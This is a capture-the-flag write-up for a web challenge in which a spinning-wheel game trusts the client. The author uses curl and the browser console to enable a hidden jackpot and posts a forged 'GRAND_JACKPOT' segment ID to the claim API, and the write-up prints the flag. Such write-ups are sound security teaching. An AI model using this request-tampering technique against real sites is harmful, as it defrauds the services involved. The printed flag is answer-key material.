## Challenge Title: SPIN YOUR LUCK 
 
### Flag: HQ11{e655c7247d9e69ffea482bc5850e2120}  

 
1. First, I checked the target website using curl. 
2. curl -i http://challenge.tcshackquest.com:40121/ 
3. The website displayed a spinning wheel with multiple rewards, including a GRAND JACKPOT. 
4. I saved the HTML source for further investigation. 
5. curl -s http://challenge.tcshackquest.com:40121/ -o jackpot.html 
6. Analyzing JavaScript 
7. While inspecting the HTML, I discovered that the website loads its main game logic from /js/wheel.js. 
8. I downloaded the JavaScript file: 
curl -s http://challenge.tcshackquest.com:40121/js/wheel.js -o wheel.js 
9. Then searched for interesting functions and variables: 
10. grep -niE 'random|jackpot|flag|fetch|spin|api' wheel.js 
11. I discovered an important configuration: 
12. jackpotEnabled: false 
13. The JavaScript also contained this condition: 
const pool = config.jackpotEnabled ? segments.slice() : segments.filter((seg) => !seg.isJackpot); 
14. This meant the jackpot was excluded from normal spin outcomes. 
15. Another interesting discovery was that the configuration was exposed globally: 
16. window.WHEEL_CONFIG = WHEEL_CONFIG; 
17. Enabling the Jackpot 
18. I opened the challenge website, pressed F12, and selected the browser Console. 
19. Then executed: 
WHEEL_CONFIG.jackpotEnabled = true; 
20. This enabled the jackpot in the client-side game logic.   
21. Discovering the API Endpoints 
22. While investigating wheel.js, I found two important API endpoints: 
23. POST /api/spins 
24. POST /api/claim-jackpot 
25. The first endpoint generates a spin ID, while the second submits the jackpot claim. 
26. The relevant JavaScript logic was: 
const tokenRes = await fetch('/api/spins', { method: 'POST' }); 
27. And the claim request: 
fetch('/api/claim-jackpot', { method: 'POST', headers: { 'Content-Type': 
'application/json' }, body: JSON.stringify({ spinId, segmentId: segment.id }) }); 
28. Generating a Spin ID 
29. I tested the first API endpoint using curl: 
curl -i -X POST http://challenge.tcshackquest.com:40121/api/spins 
30. The server responded successfully: 
{ "spinId": "98070a8a-4949-46ac-8c1b-5711496119c1"} 
31. This confirmed that the server was generating spin tokens. 
32. Submitting the Jackpot Claim 
33. Next, I used the generated spin ID and submitted a GRAND_JACKPOT claim. 
curl -i -X POST http://challenge.tcshackquest.com:40121/api/claim-jackpot -H "Content-Type: application/json" -d '{"spinId":"98070a8a-4949-46ac-8c1b5711496119c1","segmentId":"GRAND_JACKPOT"}' 
34. The purpose was to test whether the backend independently validated the jackpot result or trusted the segment ID supplied by the client. 
35. Flag : HQ11{e655c7247d9e69ffea482bc5850e2120}
